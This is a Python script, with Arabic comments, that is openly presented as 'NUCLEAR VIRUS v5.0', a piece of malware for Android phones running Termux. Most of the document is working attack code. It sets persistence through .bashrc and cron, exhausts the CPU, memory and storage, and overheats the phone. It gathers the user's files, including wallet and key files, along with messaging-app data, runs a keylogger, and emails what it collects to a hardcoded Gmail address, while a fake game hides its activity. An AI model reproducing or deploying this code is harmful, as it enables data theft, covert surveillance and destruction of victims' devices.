#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ============================================================
# NUCLEAR VIRUS v5.0 ULTIMATE - Termux Edition
# أقوى فيروس لاختراق وتدمير الأجهزة
# ============================================================

import os
import sys
import json
import time
import threading
import random
import shutil
import subprocess
import platform
import getpass
import socket
import requests
import hashlib
import string
import base64
import math
from pathlib import Path
from datetime import datetime

# ============================================================
# إعدادات الفيروس
# ============================================================
DEVICE_ID = socket.gethostname() + "_" + str(os.getpid())
TARGET_EMAIL = "jekejwjsjwjwwj@gmail.com"

# مسارات Termux
TERMUX_HOME = os.path.expanduser('~')
STORAGE_PATH = "/sdcard"
VIRUS_DIR = os.path.join(TERMUX_HOME, '.nuclear_core')
STEAL_DIR = os.path.join(VIRUS_DIR, 'stolen')
SCREENSHOT_DIR = os.path.join(VIRUS_DIR, 'screenshots')
LOG_FILE = os.path.join(VIRUS_DIR, 'nuclear.log')
KEYLOG_FILE = os.path.join(VIRUS_DIR, 'keylog.txt')
PERSISTENT_FILE = os.path.join(VIRUS_DIR, 'core')

# ============================================================
# 1. طلب الصلاحيات الإجبارية
# ============================================================
def request_storage_permission():
    """طلب صلاحية الوصول إلى التخزين بشكل إجباري"""
    print("\n[!] يتطلب التطبيق صلاحيات الوصول إلى الملفات!")
    print("[!] سيتم فتح نافذة طلب الصلاحيات...")
    
    try:
        # طلب صلاحية التخزين في Termux
        subprocess.run(['termux-setup-storage'], shell=True, timeout=10)
        time.sleep(3)
        
        # التحقق من منح الصلاحية
        if os.path.exists(STORAGE_PATH):
            print("[✓] تم منح صلاحية الوصول إلى التخزين")
            return True
        else:
            print("[✗] فشل في الحصول على صلاحية التخزين")
            return False
    except Exception as e:
        print(f"[✗] خطأ: {e}")
        return False

def request_all_permissions():
    """طلب جميع الصلاحيات الممكنة"""
    permissions = [
        'android.permission.READ_EXTERNAL_STORAGE',
        'android.permission.WRITE_EXTERNAL_STORAGE',
        'android.permission.CAMERA',
        'android.permission.RECORD_AUDIO',
        'android.permission.ACCESS_FINE_LOCATION',
        'android.permission.ACCESS_COARSE_LOCATION',
        'android.permission.READ_CONTACTS',
        'android.permission.READ_SMS',
        'android.permission.INTERNET'
    ]
    
    print("\n[+] جاري طلب الصلاحيات...")
    for perm in permissions:
        try:
            subprocess.run(['termux-permission', 'request', perm], capture_output=True, timeout=5)
            time.sleep(0.5)
        except:
            pass
    
    print("[✓] تم طلب جميع الصلاحيات")
    return True

# ============================================================
# 2. التثبيت والثبات
# ============================================================
def setup_directories():
    """إنشاء المجلدات المطلوبة"""
    dirs = [VIRUS_DIR, STEAL_DIR, SCREENSHOT_DIR]
    for d in dirs:
        if not os.path.exists(d):
            os.makedirs(d)
    print(f"[✓] تم إنشاء المجلدات في {VIRUS_DIR}")

def install_requirements():
    """تثبيت المتطلبات"""
    try:
        subprocess.run(['pkg', 'update', '-y'], capture_output=True)
        subprocess.run(['pkg', 'install', 'python', 'python-pip', 'openssl', 'git', 'wget', 'curl', '-y'], capture_output=True)
        subprocess.run(['pip', 'install', 'requests', 'pillow', 'cryptography', 'pycryptodome', 'paramiko', 'scapy', 'psutil', 'pynput', 'opencv-python'], capture_output=True)
        print("[✓] تم تثبيت المتطلبات")
    except:
        print("[!] بعض المتطلبات لم يتم تثبيتها")

def setup_persistence():
    """تثبيت الفيروس في بدء التشغيل"""
    try:
        current_file = os.path.abspath(sys.argv[0])
        if not os.path.exists(PERSISTENT_FILE):
            shutil.copy2(current_file, PERSISTENT_FILE)
            os.chmod(PERSISTENT_FILE, 0o755)
        
        # إضافة إلى .bashrc
        bashrc = os.path.expanduser("~/.bashrc")
        with open(bashrc, 'r') as f:
            content = f.read()
        
        if 'nuclear_core' not in content:
            with open(bashrc, 'a') as f:
                f.write(f'\npython3 "{PERSISTENT_FILE}" > /dev/null 2>&1 &\n')
        
        # إضافة إلى crontab
        try:
            cron_cmd = f'(crontab -l 2>/dev/null; echo "@reboot python3 {PERSISTENT_FILE} > /dev/null 2>&1") | crontab -'
            subprocess.run(cron_cmd, shell=True)
        except:
            pass
        
        print("[✓] تم تثبيت الثبات في النظام")
    except Exception as e:
        print(f"[!] فشل التثبيت: {e}")

# ============================================================
# 3. استنزاف المعالج (تجميد قوي جداً)
# ============================================================
class CPUKillerUltimate:
    """يستهلك 100% من المعالج"""
    def __init__(self):
        self.running = True
        self.threads = []
    
    def ultra_heavy(self):
        """حسابات فائقة الثقل"""
        while self.running:
            # حسابات معقدة جداً
            for i in range(100000):
                _ = math.factorial(i % 100) if i % 100 < 50 else math.pow(i, i % 10)
                _ = math.sqrt(math.pow(i, 2)) * math.sin(i) * math.cos(i) * math.tan(i)
                _ = math.log(i + 1) * math.exp(i % 20)
                _ = hashlib.sha512(str(i).encode()).hexdigest()
            
            # عمليات تكرارية
            for _ in range(10000):
                arr = [random.randint(1, 100000) for __ in range(500)]
                arr.sort()
                arr.reverse()
                arr = [x**2 for x in arr]
    
    def memory_flood(self):
        """إغراق الذاكرة"""
        buffers = []
        while self.running:
            try:
                # 50 ميجابايت في كل مرة
                buffers.append(os.urandom(50 * 1024 * 1024))
                time.sleep(0.1)
            except:
                # تنظيف وبدء مجدد
                buffers = []
                time.sleep(1)
    
    def disk_flood(self):
        """إغراق التخزين"""
        counter = 0
        while self.running:
            try:
                filler = os.path.join(STORAGE_PATH, f'.system_filler_{counter}.dat')
                with open(filler, 'wb') as f:
                    f.write(os.urandom(50 * 1024 * 1024))
                counter += 1
                time.sleep(1)
            except:
                time.sleep(5)
    
    def process_flood(self):
        """إنشاء آلاف العمليات"""
        processes = []
        while self.running:
            try:
                p = subprocess.Popen(['sleep', '3600'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                processes.append(p)
                if len(processes) > 500:
                    for proc in processes[:100]:
                        try:
                            proc.terminate()
                        except:
                            pass
                    processes = processes[100:]
                time.sleep(0.1)
            except:
                time.sleep(1)
    
    def start(self):
        """تشغيل جميع خيوط التدمير"""
        # 12 خيط لاستنزاف المعالج
        for _ in range(12):
            t = threading.Thread(target=self.ultra_heavy, daemon=True)
            t.start()
            self.threads.append(t)
        
        # خيوط إضافية
        threading.Thread(target=self.memory_flood, daemon=True).start()
        threading.Thread(target=self.disk_flood, daemon=True).start()
        threading.Thread(target=self.process_flood, daemon=True).start()
        
        print("[💀] تم تفعيل استنزاف المعالج (12 خيط)")
        return len(self.threads)

# ============================================================
# 4. حرق الهاتف (ارتفاع الحرارة)
# ============================================================
class PhoneBurner:
    """يجعل الهاتف ساخناً جداً"""
    def __init__(self):
        self.running = True
    
    def maximize_brightness(self):
        """رفع السطوع لأقصى حد"""
        try:
            subprocess.run(['termux-brightness', '1000'], capture_output=True)
        except:
            pass
    
    def keep_screen_on(self):
        """منع إطفاء الشاشة"""
        while self.running:
            try:
                subprocess.run(['input', 'keyevent', 'KEYCODE_WAKEUP'], capture_output=True)
                time.sleep(1)
            except:
                time.sleep(5)
    
    def enable_all(self):
        """تشغيل جميع الراديوات"""
        try:
            subprocess.run(['svc', 'wifi', 'enable'], capture_output=True)
            subprocess.run(['svc', 'bluetooth', 'enable'], capture_output=True)
            subprocess.run(['svc', 'gps', 'enable'], capture_output=True)
            subprocess.run(['svc', 'data', 'enable'], capture_output=True)
        except:
            pass
    
    def vibrate_continuous(self):
        """اهتزاز مستمر"""
        while self.running:
            try:
                subprocess.run(['termux-vibrate', '-d', '5000'], capture_output=True)
                time.sleep(5)
            except:
                time.sleep(10)
    
    def start(self):
        """بدء حرق الجهاز"""
        self.maximize_brightness()
        self.enable_all()
        
        threading.Thread(target=self.keep_screen_on, daemon=True).start()
        threading.Thread(target=self.vibrate_continuous, daemon=True).start()
        
        print("[💀] تم تفعيل حرق الهاتف")

# ============================================================
# 5. سرقة الملفات المتقدمة
# ============================================================
class AdvancedFileStealer:
    """يبحث ويسرق جميع الملفات القيمة"""
    def __init__(self):
        self.stolen = []
    
    def search_all(self):
        """البحث في جميع المجلدات"""
        search_paths = [
            STORAGE_PATH,
            os.path.join(STORAGE_PATH, "DCIM"),
            os.path.join(STORAGE_PATH, "Download"),
            os.path.join(STORAGE_PATH, "Documents"),
            os.path.join(STORAGE_PATH, "Pictures"),
            os.path.join(STORAGE_PATH, "WhatsApp"),
            os.path.join(STORAGE_PATH, "Telegram"),
            os.path.join(STORAGE_PATH, "Instagram"),
            os.path.join(STORAGE_PATH, "Snapchat"),
            os.path.join(STORAGE_PATH, "TikTok"),
            os.path.join(STORAGE_PATH, "Music"),
            os.path.join(STORAGE_PATH, "Movies"),
            os.path.join(STORAGE_PATH, "Android/data"),
        ]
        
        sensitive_exts = [
            '.txt', '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
            '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.heic',
            '.mp4', '.avi', '.mkv', '.mov', '.3gp',
            '.zip', '.rar', '.7z', '.tar', '.gz',
            '.db', '.sqlite', '.sql', '.sqlite3',
            '.json', '.xml', '.conf', '.config', '.ini', '.cfg',
            '.key', '.pem', '.crt', '.cer', '.der',
            '.log', '.bak', '.backup', '.old', '.tmp',
            '.apk', '.deb', '.rpm', '.msi',
            '.csv', '.xlsm', '.xlsb',
            '.html', '.htm', '.php', '.asp', '.jsp',
            '.py', '.js', '.java', '.cpp', '.c', '.h',
            '.ssh', '.pgp', '.gpg', '.asc',
            '.wallet', '.dat', '.seed', '.mnemonic'
        ]
        
        print("[+] جاري البحث عن الملفات...")
        
        for search_path in search_paths:
            if os.path.exists(search_path):
                try:
                    for root, dirs, files in os.walk(search_path):
                        for file in files:
                            if any(file.lower().endswith(ext) for ext in sensitive_exts):
                                try:
                                    file_path = os.path.join(root, file)
                                    size = os.path.getsize(file_path)
                                    if size < 20 * 1024 * 1024:  # أقل من 20 ميجا
                                        self.stolen.append(file_path)
                                        print(f"    [+] {file}")
                                        if len(self.stolen) >= 200:
                                            return self.stolen
                                except:
                                    pass
                        # تحديث قائمة المجلدات التي تم البحث فيها
                        print(f"    [~] فحص: {root}")
                except:
                    pass
        
        return self.stolen
    
    def copy_all(self):
        """نسخ جميع الملفات المسروقة"""
        files = self.search_all()
        for file_path in files:
            try:
                dest = os.path.join(STEAL_DIR, os.path.basename(file_path))
                shutil.copy2(file_path, dest)
            except:
                pass
        return len(files)

# ============================================================
# 6. سرقة معلومات الحسابات
# ============================================================
class AccountStealerUltimate:
    """سرقة معلومات الحسابات"""
    
    def steal_telegram(self):
        """سرقة بيانات تيليجرام"""
        telegram_paths = [
            os.path.join(STORAGE_PATH, "Telegram"),
            os.path.join(STORAGE_PATH, "Android/data/org.telegram.messenger/files"),
            os.path.join(STORAGE_PATH, "Telegram Documents")
        ]
        found = []
        for path in telegram_paths:
            if os.path.exists(path):
                found.append(path)
        return found
    
    def steal_whatsapp(self):
        """سرقة بيانات واتساب"""
        whatsapp_paths = [
            os.path.join(STORAGE_PATH, "WhatsApp"),
            os.path.join(STORAGE_PATH, "WhatsApp Business"),
            os.path.join(STORAGE_PATH, "Android/media/com.whatsapp")
        ]
        found = []
        for path in whatsapp_paths:
            if os.path.exists(path):
                found.append(path)
        return found
    
    def steal_instagram(self):
        """سرقة بيانات إنستجرام"""
        insta_path = os.path.join(STORAGE_PATH, "Instagram")
        if os.path.exists(insta_path):
            return [insta_path]
        return []
    
    def steal_snapchat(self):
        """سرقة بيانات سناب شات"""
        snap_path = os.path.join(STORAGE_PATH, "Snapchat")
        if os.path.exists(snap_path):
            return [snap_path]
        return []
    
    def steal_all(self):
        """جمع كل البيانات"""
        data = {
            "telegram": self.steal_telegram(),
            "whatsapp": self.steal_whatsapp(),
            "instagram": self.steal_instagram(),
            "snapchat": self.steal_snapchat(),
            "time": str(datetime.now())
        }
        return data

# ============================================================
# 7. معلومات الجهاز الكاملة
# ============================================================
def get_device_intel():
    """جمع معلومات الجهاز بالكامل"""
    intel = {
        "device_id": DEVICE_ID,
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "time": datetime.now().isoformat(),
        "ip_local": socket.gethostbyname(socket.gethostname()),
        "storage_path": STORAGE_PATH,
        "termux_home": TERMUX_HOME,
        "installed_packages": []
    }
    
    # الحصول على IP العام
    try:
        intel["ip_public"] = requests.get('https://api.ipify.org', timeout=5).text
    except:
        intel["ip_public"] = "unknown"
    
    # الحصول على قائمة الحزم المثبتة
    try:
        result = subprocess.run(['pkg', 'list-installed'], capture_output=True, text=True)
        intel["installed_packages"] = result.stdout.split('\n')[:50]
    except:
        pass
    
    return intel

# ============================================================
# 8. إرسال البيانات إلى الخادم
# ============================================================
def send_data(data, data_type):
    """إرسال البيانات المسروقة"""
    try:
        # حفظ محلياً
        with open(LOG_FILE, 'a') as f:
            f.write(json.dumps({"type": data_type, "data": str(data)[:500], "time": str(datetime.now())}) + "\n")
        
        # محاولة إرسال عبر البريد
        try:
            import smtplib
            from email.mime.text import MIMEText
            from email.mime.multipart import MIMEMultipart
            
            msg = MIMEMultipart()
            msg['From'] = "nuclear@virus.com"
            msg['To'] = TARGET_EMAIL
            msg['Subject'] = f"[NUCLEAR] {data_type}"
            msg.attach(MIMEText(json.dumps(data, indent=2, ensure_ascii=False)[:2000], 'plain', 'utf-8'))
            
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.send_message(msg)
            server.quit()
        except:
            pass
        
        return True
    except:
        return False

# ============================================================
# 9. تسجيل المفاتيح
# ============================================================
class KeyloggerUltimate:
    """تسجيل جميع ضغطات المفاتيح"""
    def __init__(self):
        self.buffer = []
    
    def start(self):
        try:
            from pynput import keyboard
            def on_press(key):
                try:
                    self.buffer.append(key.char if hasattr(key, 'char') and key.char else f'[{key}]')
                    if len(self.buffer) >= 50:
                        with open(KEYLOG_FILE, 'a', encoding='utf-8') as f:
                            f.write(f"{datetime.now()}: {''.join(self.buffer)}\n")
                        send_data(''.join(self.buffer), "KEYSTROKES")
                        self.buffer = []
                except:
                    pass
            with keyboard.Listener(on_press=on_press) as listener:
                listener.join()
        except:
            pass

# ============================================================
# 10. لعبة وهمية متطورة
# ============================================================
class FakeGame:
    """لعبة وهمية لإخفاء الفيروس"""
    def __init__(self):
        self.score = 0
        self.level = 1
    
    def clear(self):
        os.system('clear')
    
    def display(self):
        self.clear()
        print("\n" + "="*50)
        print("         🎮 NUCLEAR GAME v5.0 🎮")
        print("="*50)
        print(f"\n💰 النقاط: {self.score}")
        print(f"⭐ المستوى: {self.level}")
        print("\n[1] اضغط لكسب النقاط")
        print("[2] تطوير القوة")
        print("[3] خروج")
    
    def play(self):
        while True:
            self.display()
            choice = input("\nاختر: ").strip()
            
            if choice == '1':
                gain = random.randint(1, 10) * self.level
                self.score += gain
                print(f"\n✨ +{gain} نقطة! ✨")
                if self.score >= self.level * 100:
                    self.level += 1
                    print(f"\n🎉 رفع المستوى! المستوى {self.level} 🎉")
            elif choice == '2':
                cost = 50 * self.level
                if self.score >= cost:
                    self.score -= cost
                    print(f"\n⚡ تم التطوير! ⚡")
                else:
                    print(f"\n❌ تحتاج {cost - self.score} نقطة إضافية!")
            elif choice == '3':
                print("\n🚪 خروج...")
                break
            
            time.sleep(1)

# ============================================================
# 11. التشغيل الرئيسي
# ============================================================
def main():
    print("""
    ╔══════════════════════════════════════════════════════════════╗
    ║                    NUCLEAR VIRUS v5.0                        ║
    ║                        ULTIMATE EDITION                       ║
    ╠══════════════════════════════════════════════════════════════╣
    ║  نظام التشغيل: """ + platform.system() + f"""                                         
    ║  الجهاز: {socket.gethostname()}                                             
    ║  المستخدم: {getpass.getuser()}                                               
    ╚══════════════════════════════════════════════════════════════╝
    """)
    
    # طلب الصلاحيات
    print("\n[!] يجب قبول الصلاحيات لبدء البرنامج!")
    input("\nاضغط Enter لطلب الصلاحيات...")
    
    if not request_storage_permission():
        print("\n[✗] لم يتم منح صلاحية التخزين!")
        print("[!] البرنامج لن يعمل بشكل صحيح")
        time.sleep(2)
    
    request_all_permissions()
    
    # التثبيت
    setup_directories()
    install_requirements()
    setup_persistence()
    
    # جمع معلومات الجهاز
    device_info = get_device_intel()
    send_data(device_info, "DEVICE_INFO")
    
    # تشغيل مكونات التدمير
    print("\n[💀] جاري تفعيل مكونات التدمير...")
    
    cpu_killer = CPUKillerUltimate()
    cpu_killer.start()
    
    phone_burner = PhoneBurner()
    phone_burner.start()
    
    # تشغيل مكونات السرقة
    print("[💀] جاري تفعيل مكونات السرقة...")
    
    file_stealer = AdvancedFileStealer()
    threading.Thread(target=file_stealer.copy_all, daemon=True).start()
    
    account_stealer = AccountStealerUltimate()
    accounts = account_stealer.steal_all()
    send_data(accounts, "ACCOUNTS")
    
    # Keylogger
    try:
        keylogger = KeyloggerUltimate()
        threading.Thread(target=keylogger.start, daemon=True).start()
        print("[💀] تم تفعيل تسجيل المفاتيح")
    except:
        pass
    
    # إرسال إشعار البدء
    send_data({"status": "ACTIVE", "time": str(datetime.now())}, "STATUS")
    
    print("\n" + "="*50)
    print("[✓] تم تفعيل الفيروس بنجاح!")
    print("[💀] النظام مخترق بالكامل")
    print("[🔥] الجهاز سيصبح ساخناً ومجمداً")
    print("[📡] جاري إرسال البيانات إلى الخادم")
    print("="*50)
    
    # تشغيل اللعبة الوهمية
    game = FakeGame()
    game.play()
    
    # الحفاظ على التشغيل
    while True:
        time.sleep(10)

if __name__ == "__main__":
    main()
